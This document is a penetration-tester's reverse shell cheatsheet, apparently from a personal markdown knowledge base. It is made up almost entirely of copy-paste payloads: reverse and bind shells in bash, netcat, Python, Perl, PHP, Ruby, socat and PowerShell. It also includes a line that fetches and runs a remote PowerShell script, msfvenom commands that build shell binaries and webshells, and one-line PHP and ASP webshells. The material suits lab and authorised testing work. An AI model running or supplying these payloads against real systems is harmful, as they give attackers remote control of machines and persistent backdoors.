---
tags: [tool, reference]
---
# Reverse Shell Cheatsheet

> Copy-paste payloads by interpreter/platform. Set `LHOST`/`LPORT` first. Start your listener before firing.
> Related: [[Reverse and Bind Shells]] · [[Shell Upgrade and TTY]]

> Set once: `export LHOST=10.10.14.5 LPORT=443`. Listener: `nc -lvnp 443` (or `rlwrap nc -lvnp 443`).
> **Prefer LPORT 443/80/53** — commonly allowed outbound.

## Linux
```bash
# bash (most common)
bash -i >& /dev/tcp/LHOST/LPORT 0>&1
bash -c 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1'          # wrap for web params
# sh fallback (in a web/injection context)
0<&196;exec 196<>/dev/tcp/LHOST/LPORT; sh <&196 >&196 2>&196

# netcat
nc LHOST LPORT -e /bin/bash                              # if -e supported
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc LHOST LPORT >/tmp/f    # no -e

# python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("LHOST",LPORT));[os.dup2(s.fileno(),f) for f in(0,1,2)];import pty;pty.spawn("/bin/bash")'

# perl
perl -e 'use Socket;$i="LHOST";$p=LPORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# php
php -r '$s=fsockopen("LHOST",LPORT);exec("/bin/sh -i <&3 >&3 2>&3");'

# ruby
ruby -rsocket -e'exit if fork;c=TCPSocket.new("LHOST",LPORT);loop{c.gets.chomp!;(exit! if $_=="exit");($_=~/cd (.+)/i?(Dir.chdir($1)):(IO.popen($_,?r){|io|c.print io.read}))rescue c.puts "err"}'

# socat (full PTY) — see [[Shell Upgrade and TTY]]
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:LHOST:LPORT
```

## Windows
```powershell
# PowerShell one-liner (base64 it to survive quoting — msfvenom or manual)
powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('LHOST',LPORT);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($s2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"

# nc.exe (transfer it first → [[File Transfers]])
nc.exe LHOST LPORT -e cmd.exe
nc.exe LHOST LPORT -e powershell.exe

# ConPtyShell (fully interactive) — run Invoke-ConPtyShell after downloading it
IEX(IWR http://LHOST/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell LHOST LPORT
```

## msfvenom-generated payloads (files/webshells)
```bash
msfvenom -p linux/x64/shell_reverse_tcp   LHOST=$LHOST LPORT=$LPORT -f elf  -o shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe  -o shell.exe
msfvenom -p php/reverse_php               LHOST=$LHOST LPORT=$LPORT -f raw  -o shell.php
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f asp  -o shell.asp
msfvenom -p java/jsp_shell_reverse_tcp    LHOST=$LHOST LPORT=$LPORT -f raw  -o shell.jsp
msfvenom -p java/jsp_shell_reverse_tcp    LHOST=$LHOST LPORT=$LPORT -f war  -o shell.war
msfvenom -p windows/x64/exec CMD='...'    -f msi -o evil.msi        # → [[Registry and AlwaysInstallElevated]]
```

## Bind shells (target listens, you connect in)
Concept, decision matrix, and troubleshooting → [[Reverse and Bind Shells]]. **No LHOST** — set only the target's
listen port. `export RHOST=10.10.10.20 RPORT=4444`.

**Payloads that make the TARGET listen:**
```bash
# Linux — netcat (-e), else the mkfifo bind:
nc -lvnp 4444 -e /bin/bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc -lvnp 4444 > /tmp/f

# Linux — socat bind with a clean PTY (no stty needed):
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane

# Linux — python (portable, self-stabilising):
python3 -c 'import socket,os,pty;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",4444));s.listen(1);c,_=s.accept();[os.dup2(c.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'

# Linux — perl:
perl -e 'use Socket;$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));setsockopt(S,SOL_SOCKET,SO_REUSEADDR,1);bind(S,sockaddr_in($p,INADDR_ANY));listen(S,5);accept(C,S);open(STDIN,">&C");open(STDOUT,">&C");open(STDERR,">&C");exec("/bin/sh -i");'

# Windows — nc.exe (transfer first → [[File Transfers]]):
nc.exe -lvnp 4444 -e cmd.exe

# msfvenom bind binaries (LPORT = listen port on victim; stageless so plain nc connects):
msfvenom -p linux/x64/shell_bind_tcp   LPORT=4444 -f elf -o bind
msfvenom -p windows/x64/shell_bind_tcp LPORT=4444 -f exe -o bind.exe
```
**Connect in from Kali:**
```bash
nc -nv $RHOST $RPORT                                 # plain
rlwrap nc -nv $RHOST $RPORT                           # arrow keys / history
socat FILE:`tty`,raw,echo=0 TCP:$RHOST:$RPORT         # full PTY (matches the socat bind above)

# Diagnose a failure — refused (RST) = nothing listening; timeout = firewall dropping inbound:
nmap -Pn -p $RPORT --reason $RHOST
```

## Web / one-line webshells
```php
<?php system($_GET['c']); ?>                 // PHP:  ?c=id
<?php echo passthru($_GET['c']); ?>
```
```asp
<% eval request("c") %>                        <!-- classic ASP -->
```

## Quick reference
- **Upgrade the shell immediately** after catching it. → [[Shell Upgrade and TTY]]
- **Nothing catches?** Wrong LHOST (use `tun0` IP), firewalled port (try 443/80/53), or bad quoting/encoding
  in a web param (URL-encode `&`, `>`, spaces). → [[Reverse and Bind Shells]]
- Great external reference: PayloadsAllTheThings, revshells.com (generate any of the above).
